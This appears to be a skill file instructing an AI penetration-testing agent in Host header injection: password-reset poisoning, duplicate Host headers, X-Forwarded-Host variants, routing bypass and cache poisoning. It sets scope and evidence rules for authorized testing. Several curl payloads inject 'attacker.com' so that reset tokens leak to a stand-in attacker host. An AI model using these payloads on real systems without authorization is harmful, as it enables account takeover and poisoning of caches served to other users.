---
name: attack-host-header
description: "Host header injection — password reset poisoning, cache poisoning, routing bypass, SSRF via Host"
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-host-header`
> (`.cyberstrike/skill/attack-host-header/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`). Source: https://github.com/CyberStrikeus/CyberStrike
> (AGPL-3.0-only; Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; ARTEX operating rules and provenance added; CyberStrike-only
> tool references are rewritten or flagged for review. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests
>   through the task's recording proxy/egress controls; respect the task noise
>   profile, impact budget and approval gates.
> - Use the ARTEX tools actually bound to you (`traffic_search`, `traffic_get`,
>   `diff_identity`, `record_fact`, `record_coverage`, `report_finding`,
>   `bind_finding_traffic`, `insert_assets`, `dnslog`, `Skill`, ...) and binaries
>   present in the executor image. If a tool named below is absent, say so and
>   use the closest bound ARTEX tool instead of inventing one.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded
>   traffic (`traffic_refs` with `baseline` and `proof` roles) and verbatim
>   `evidence_quotes`; `prove_goal` fails closed without verified evidence.
> - Out-of-band testing uses only the operator-configured `dnslog` platform; never
>   public interactsh/request-bin services. Do not run destructive or
>   denial-of-service tests outside the written impact budget.

# Host Header Injection

## Objective

Exploit web server reliance on the Host header to poison password reset links, web caches, or route requests to internal services.

## Testing Methodology

### Phase 1: Password Reset Poisoning

```bash
# Trigger password reset with injected Host
curl -X POST https://TARGET/forgot-password \
  -H "Host: attacker.com" \
  -d "email=victim@example.com"

# X-Forwarded-Host variant
curl -X POST https://TARGET/forgot-password \
  -H "X-Forwarded-Host: attacker.com" \
  -d "email=victim@example.com"
```

If the reset email link contains `attacker.com`, the token is leaked when victim clicks.

### Phase 2: Duplicate Host Headers

```bash
# Two Host headers
curl https://TARGET/ \
  -H "Host: TARGET" \
  -H "Host: attacker.com"

# Host with port injection
curl https://TARGET/ \
  -H "Host: TARGET:@attacker.com"
```

### Phase 3: X-Forwarded-Host / X-Host

```bash
curl https://TARGET/ -H "X-Forwarded-Host: attacker.com"
curl https://TARGET/ -H "X-Host: attacker.com"
curl https://TARGET/ -H "X-Forwarded-Server: attacker.com"
curl https://TARGET/ -H "X-Original-URL: /admin"
curl https://TARGET/ -H "X-Rewrite-URL: /admin"
```

### Phase 4: Absolute URL Routing

```bash
# Absolute URL overrides Host header
curl "https://TARGET/api" \
  -H "Host: internal-admin.TARGET"
```

### Phase 5: Web Cache Poisoning via Host

```bash
# If response is cached with injected host
curl https://TARGET/ -H "X-Forwarded-Host: attacker.com" -H "X-Cache: miss"
# Subsequent requests from any user will get poisoned response
```

## What Constitutes a Finding

| Finding | Severity |
|---------|----------|
| Password reset link contains injected host | Critical (P1) |
| Cache poisoned with injected host/links | High (P2) |
| Internal routing bypass (access /admin) | High (P2) |
| Host header reflected in page without sanitization | Medium (P3) |

## Evidence Requirements

- Request with injected Host header
- Response/email showing injected domain
- For cache poisoning: cached response serving injected content
- For password reset: full reset URL with attacker domain

## References

- [PortSwigger: Host Header Attacks](https://portswigger.net/web-security/host-header)
- [OWASP: Host Header Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection)
